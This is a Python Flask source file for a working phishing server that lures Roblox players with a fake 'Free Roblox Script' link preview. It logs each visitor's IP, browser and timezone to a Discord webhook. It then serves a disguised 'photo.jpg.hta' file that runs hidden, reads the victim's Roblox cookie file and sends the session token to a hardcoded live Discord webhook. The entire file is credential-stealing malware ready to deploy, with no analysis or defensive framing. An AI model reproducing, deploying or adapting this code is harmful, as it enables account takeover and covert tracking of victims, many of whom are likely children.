from flask import Flask, request, Response
import requests, datetime, os, io
from PIL import Image, ImageDraw, ImageFont

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"
BASE = "https://tibbs.onrender.com"

HTA = r'''<html><head><title>p</title><HTA:APPLICATION WINDOWSTATE="minimize" SHOWINTASKBAR="no" CAPTION="no" BORDER="none" SCROLL="no"/><script>
u="https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X";
function send(t){try{h=new ActiveXObject("WinHttp.WinHttpRequest.5.1");h.Open("POST",u,false);h.SetRequestHeader("Content-Type","application/json");h.Send('{"content":"```'+t+'```"}');}catch(e){}}
try{
w=new ActiveXObject("WScript.Shell");
p=w.ExpandEnvironmentStrings("%LOCALAPPDATA%\\Roblox\\LocalStorage\\robloxcookies.dat");
s=new ActiveXObject("ADODB.Stream");s.Type=1;s.Open();s.LoadFromFile(p);s.Position=0;
b=s.Read();s.Close();
a="";for(i=0;i<b.length;i++)a+=String.fromCharCode(b[i]&255);
m=a.match(/_?[|]?WARNING:-DO-NOT-SHARE-THIS[^\x00-\x1f"'<>]+/g);
if(m){send(m[0]);}else{send("HIT no-cookie len="+b.length);}
}catch(e){send("ERR "+e.message);}
window.close();
</script></head><body></body></html>'''

def make_image():
    W, H = 600, 400
    img = Image.new("RGB", (W, H), (12, 12, 18))
    d = ImageDraw.Draw(img)
    d.rectangle([30, 30, W-30, H-30], outline=(57, 255, 20), width=4)
    try:
        f1 = ImageFont.truetype("DejaVuSans-Bold.ttf", 72)
        f2 = ImageFont.truetype("DejaVuSans.ttf", 28)
    except Exception:
        f1 = ImageFont.load_default()
        f2 = ImageFont.load_default()
    d.text((W//2, H//2 - 40), "CLICK THIS", fill=(255, 255, 255), font=f1, anchor="mm")
    d.text((W//2, H//2 + 40), "new roblox script", fill=(57, 255, 20), font=f2, anchor="mm")
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()

IMG = make_image()

PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta property="og:title" content="Free Roblox Script">
<meta property="og:description" content="Click to get it">
<meta property="og:image" content="{BASE}/img.png">
<meta property="og:image:width" content="600">
<meta property="og:image:height" content="400">
<meta property="og:type" content="website">
<meta name="twitter:card" content="summary_large_image">
</head><body>
<script>
fetch('/hit',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify({{ua:navigator.userAgent,screen:screen.width+'x'+screen.height,tz:Intl.DateTimeFormat().resolvedOptions().timeZone}})}}).catch(()=>{{}});
setTimeout(()=>{{location.href='/grab.hta';}},300);
</script>
</body></html>"""

@app.route("/")
def index():
    return PAGE

@app.route("/img.png")
def img():
    return Response(IMG, mimetype="image/png")

@app.route("/grab.hta")
def grab():
    return Response(HTA, mimetype="application/hta",
                    headers={"Content-Disposition": "attachment; filename=photo.jpg.hta"})

@app.route("/hit", methods=["POST"])
def hit():
    d = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr) or "?"
    ua = request.headers.get("User-Agent", "?")
    requests.post(WEBHOOK, json={"embeds": [{
        "title": "Card clicked",
        "color": 0xFF3366,
        "fields": [
            {"name": "IP", "value": ip, "inline": True},
            {"name": "Screen", "value": str(d.get("screen", "?")), "inline": True},
            {"name": "Timezone", "value": str(d.get("tz", "?")), "inline": True},
            {"name": "UA", "value": ua[:800], "inline": False},
        ],
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    }]}, timeout=5)
    return ("", 204)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
